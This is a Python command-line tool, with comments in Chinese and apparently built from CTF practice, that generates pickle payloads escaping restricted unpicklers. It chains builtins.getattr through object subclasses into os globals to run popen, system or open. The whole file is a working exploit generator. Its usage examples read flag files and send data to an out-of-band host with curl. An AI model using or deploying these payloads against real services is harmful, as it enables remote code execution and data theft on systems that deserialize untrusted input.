#!/usr/bin/env python3
"""picklejail —— 受限 unpickler 逃逸 pickle 生成器(单文件,零依赖)。

定位:实战教训工具化。「反序列化 + find_class 白名单」题型,
标准逃逸 = 白名单放行 builtins.getattr 时,用纯 pickle opcode 走
dunder 链。手搓 opcode 汇编慢且易错(实战 3 次语法返工),
本工具直接产出可 POST 的 base64。

前置纪律(必做):
  1. 先 --probe-class 探白名单(如 builtins.getattr 是否放行)。
  2. 不放行 getattr 时,试其他(builtins.set/map/eval 依题而异),
     白名单一个不放就换思路(pickle BUILD/setstate 等,本工具不管)。
  3. --enumerate 拿 subclasses 下标(在目标上执行,回显列表后
     正则定位 os._wrap_close 的 idx),再 --run 出最终弹。

链路(--run):
    str→class→object.__subclasses__()→[idx]→__init__→__globals__
    →__getitem__(FUNC)→FUNC(ARG)[→.read() 当 FUNC∈{popen,open}]
    全程只经 builtins.getattr(REDUCE),不碰 find_class。

用法:
  picklejail.py --probe-class builtins.getattr          # 白名单探测
  picklejail.py --enumerate                              # 返回 subclasses 列表
  picklejail.py --run --index 141 --func popen --arg 'cat /challenge/flag*'
  picklejail.py --run --index 141 --func open --arg /etc/hostname
  picklejail.py --run --index 141 --func system --arg 'curl http://oob/?d=x'
  --raw 输出原始 pickle 字节(hex);默认 base64;--json 直接给 {"data": ...}
"""
from __future__ import annotations

import argparse
import base64
import pickle
import sys

U, SG, REDUCE = b"\x8c", b"\x93", b"R"
EMPTY_TUPLE, MARK, TUPLE, BININT1 = b")", b"(", b"t", b"\x4b"
PROTO4, STOP = b"\x80\x04", b"."


def s(x: str) -> bytes:
    """push unicode 字符串(SHORT_BINUNICODE,<256 字节)。"""
    e = x.encode()
    if len(e) > 255:
        raise ValueError("字符串过长(>255B),拆分或缩短")
    return U + bytes([len(e)]) + e


def i(n: int) -> bytes:
    """push 0-255 整数(BININT1)。"""
    if not 0 <= n <= 255:
        raise ValueError("下标需 0-255")
    return BININT1 + bytes([n])


def G() -> bytes:
    """push builtins.getattr(经 find_class,白名单必须放行)。"""
    return s("builtins") + s("getattr") + SG


def call(fn: bytes, *args: bytes) -> bytes:
    """fn(*args):先压 callable,再压参数元组,REDUCE。"""
    if not args:
        return fn + EMPTY_TUPLE + REDUCE
    return fn + MARK + b"".join(args) + TUPLE + REDUCE


def enumerate_pickle() -> bytes:
    """返回 object.__subclasses__() 列表(用于定位目标类下标)。"""
    strcls = call(G(), s(""), s("__class__"))
    base = call(G(), strcls, s("__base__"))
    lst = call(call(G(), base, s("__subclasses__")))
    return PROTO4 + lst + STOP


def run_pickle(index: int, func: str, arg: str) -> bytes:
    lst = call(call(G(), call(G(), call(G(), s(""), s("__class__")),
                              s("__base__")), s("__subclasses__")))
    cls = call(call(G(), lst, s("__getitem__")), i(index))
    glob = call(G(), call(G(), cls, s("__init__")), s("__globals__"))
    get = call(G(), glob, s("__getitem__"))
    if func == "open":
        # os globals 里的 open 是 os.open(path, flags):fd → fdopen → read
        fd = call(call(get, s("open")), s(arg), i(0))
        fobj = call(call(get, s("fdopen")), fd)
        return PROTO4 + call(call(G(), fobj, s("read"))) + STOP
    f = call(get, s(func))
    out = call(f, s(arg))
    if func == "popen":
        out = call(call(G(), out, s("read")))
    return PROTO4 + out + STOP


def probe_pickle(module: str, name: str) -> bytes:
    """push module.name(直接过 find_class,探测白名单)。"""
    return PROTO4 + s(module) + s(name) + SG + STOP


def emit(raw: bytes, fmt: str) -> None:
    if fmt == "raw":
        print(raw.hex())
    elif fmt == "json":
        import json
        print(json.dumps({"data": base64.b64encode(raw).decode()}))
    else:
        print(base64.b64encode(raw).decode())


def main() -> int:
    ap = argparse.ArgumentParser(description="受限 unpickler 逃逸 pickle 生成器")
    ap.add_argument("--probe-class", nargs=2, metavar=("MODULE", "NAME"),
                    help="白名单探测:push module.name(如 builtins getattr)")
    ap.add_argument("--enumerate", action="store_true",
                    help="生成返回 object.__subclasses__() 的 pickle")
    ap.add_argument("--run", action="store_true", help="生成最终执行弹(需 --index/--func/--arg)")
    ap.add_argument("--index", type=int, help="os._wrap_close 在 subclasses 中的下标(--enumerate 先拿)")
    ap.add_argument("--func", help="globals 里的函数名(popen/open/system/listdir...)")
    ap.add_argument("--arg", help="函数实参(命令/路径)")
    ap.add_argument("--fmt", choices=["b64", "raw", "json"], default="b64")
    args = ap.parse_args()

    modes = [bool(args.probe_class), args.enumerate, args.run]
    if sum(modes) != 1:
        ap.error("只选一个模式:--probe-class / --enumerate / --run")

    if args.probe_class:
        emit(probe_pickle(*args.probe_class), args.fmt)
        return 0
    if args.enumerate:
        emit(enumerate_pickle(), args.fmt)
        return 0
    if not (args.index is not None and args.func and args.arg is not None):
        ap.error("--run 需要 --index N --func F --arg A")
    emit(run_pickle(args.index, args.func, args.arg), args.fmt)
    return 0


if __name__ == "__main__":
    sys.exit(main())
